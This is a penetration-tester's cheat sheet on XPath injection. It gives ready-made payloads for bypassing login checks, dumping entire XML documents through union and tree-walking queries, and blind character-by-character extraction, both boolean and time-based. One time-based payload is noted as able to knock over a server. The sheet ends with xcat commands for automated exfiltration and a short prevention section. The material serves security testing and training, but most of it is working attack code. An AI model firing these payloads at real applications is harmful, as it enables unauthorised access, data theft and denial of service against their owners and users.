# XPath Injection

XPath is a query language for XML. When user input is concatenated into an XPath query without sanitisation, we can inject, same idea as SQLi. The injection point is usually a string literal inside a predicate `[ ... ]`.

Automation: `xpath.py` (blind extractor in this folder).

---

## Syntax

```
/          root node               //        descendants
.          context node            ..        parent
@attr      attribute               text()    text children
*          any element             @*        any attribute
node[1]    first (same as [position()=1])     node[last()]
[tier=2]   predicate filter        a | b     union of two queries
```

Operators: `= != < <= > >= and or + - * div mod`.
Functions: `contains(a,b)`, `position()`, `last()`, `count(nodes)`, `name(node)`, `string-length(s)`, `substring(s,start,len)`, `true()`.

---

## Authentication Bypass

Backend query:

```xpath
/users/user[username/text()='INPUT' and password/text()='INPUT']
```

| Goal | Username payload |
|---|---|
| Known username | `admin' or '1'='1` |
| Any user (log in as first) | `' or '1'='1` |
| Hashed password (double or) | `' or true() or '` |
| Iterate by position | `' or position()=2 or '` |
| Search by substring | `' or contains(.,'admin') or '` |

A single `' or '1'='1` fails when the password is hashed (`md5()` etc.), because the password half of the `and` breaks. The double `or` (`' or true() or '`) makes the whole predicate universally true regardless of the password term.

---

## Data Exfiltration (results displayed)

Assumed query: `/a/b/c[contains(d/text(),'INPUT')]/fullstreetname`

Confirm injection:

```
q = ') or ('1'='1
```

Dump the whole document with a union that returns every text node:

```
q = ') and ('1'='2          # first query returns nothing
f = fullstreetname | //text()
```

Same result by walking up to the root from the node-select side:

```
q = ') or ('1'='1
f = ../../..//text()
```

---

## Advanced Exfiltration (output limited)

When the app only shows the first N results, walk the tree manually.

Find the schema depth: make the original query false, then append `/*[1]` probes until a value appears.

```
q = ') and ('1'='2
f = fullstreetname | /*[1]                  # array, empty response
f = fullstreetname | /*[1]/*[1]/*[1]/*[1]   # first leaf value appears -> depth 4
```

Then iterate positions right to left, "No Results!" marks the end of a level:

```
f = fullstreetname | /*[1]/*[1]/*[1]/*[2]   # next field of same record
f = fullstreetname | /*[1]/*[2]/*[1]/*[1]   # next record / dataset (re-check depth)
```

If only the predicate is injectable (no control over `f`), paginate with `position()`:

```
q = ') and (position()>0) and ('1'='1       # first 5
q = ') and (position()>5) and ('1'='1       # next 5
```

---

## Blind Exploitation

The app returns one of two responses (valid vs invalid) but no data. Use that as a boolean oracle. There is no sleep in XPath, so leak the schema first, then the data, one character at a time.

```xpath
# confirm
invalid' or '1'='1

# length of root node name
invalid' or string-length(name(/*[1]))=5 and '1'='1

# character of root node name (iterate char and position)
invalid' or substring(name(/*[1]),1,1)='u' and '1'='1

# number of children, then recurse into /users/*[1], /users/*[2] ...
invalid' or count(/users/*)=2 and '1'='1

# data: length then characters
invalid' or string-length(/users/user[1]/username)=5 and '1'='1
invalid' or substring(/users/user[1]/username,1,1)='a' and '1'='1
```

Use `< <= > >=` for a binary search instead of linear character guessing.

### Time-based

When the response is identical either way, force a quadratic iteration and read the bit from response time (around 477ms true vs 1ms false). Relies on `and` short-circuiting:

```xpath
invalid' or substring(/users/user[1]/username,1,1)='a' and count((//.)[count((//.))]) and '1'='1
```

Short-circuit behaviour is engine dependent. On large documents this payload can DoS the server, so stack more `count()` calls only on small documents.

---

## Prevention

Allowlist alphanumeric input (best). Otherwise escape or deny the control characters `' " / @ = * [ ] ( )`. Use parameterised XPath if the engine supports it. Validate expected type/format and semantic set (for example `f` can only be `fullstreetname` or `streetname`).

Tool: `xcat` for automated exfiltration.

```sh
pip3 install cython xcat
xcat detect http://host/index.php q q=BAR f=fullstreetname --true-string='!No Result'
xcat run    http://host/index.php username username=admin -m POST --true-string=successfully --encode FORM
```
